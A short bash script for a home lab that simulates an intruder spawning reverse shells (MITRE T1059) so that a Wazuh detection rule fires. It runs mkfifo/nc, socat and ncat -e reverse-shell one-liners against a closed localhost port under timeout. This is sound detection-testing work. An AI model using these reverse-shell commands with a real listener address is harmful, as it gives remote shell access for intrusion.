#!/usr/bin/env bash
# T1059 - Command and Scripting Interpreter (reverse-shell tooling).
# RgPro home-lab use ONLY. Run this ON THE MANAGER as a normal user
# (auid >= 1000) to simulate an intruder spawning a reverse shell.
#
# Harmless by design: every connection targets a CLOSED local port
# (127.0.0.1:9) and is wrapped in `timeout`, so no shell is ever exposed
# and nothing leaves the host. The point is to exercise the detection
# (rule 100400), which fires on the execution of the tooling itself.
set -u

echo "[*] T1059 simulation starting ($(date -u +%FT%TZ))"
FIFO=/tmp/rgpro_t1059_fifo

# 1. Classic FIFO reverse shell. mkfifo is the hallmark; nc is the transport.
rm -f "$FIFO"; mkfifo "$FIFO" 2>/dev/null
timeout 2 sh -c "cat $FIFO 2>/dev/null | /bin/sh -i 2>&1 | nc 127.0.0.1 9 > $FIFO 2>/dev/null" 2>/dev/null || true
rm -f "$FIFO"
echo "    ran mkfifo + nc reverse-shell pattern"

# 2. socat reverse shell (if installed).
if command -v socat >/dev/null; then
  timeout 2 socat tcp-connect:127.0.0.1:9 exec:'/bin/sh' 2>/dev/null || true
  echo "    ran socat reverse-shell pattern"
fi

# 3. ncat with command execution (if installed).
if command -v ncat >/dev/null; then
  timeout 2 ncat -e /bin/sh 127.0.0.1 9 2>/dev/null || true
  echo "    ran ncat -e pattern"
fi

echo "[*] Done. On the manager review with:"
echo "    sudo wazuh-alerts --since 5m --rule 100400"
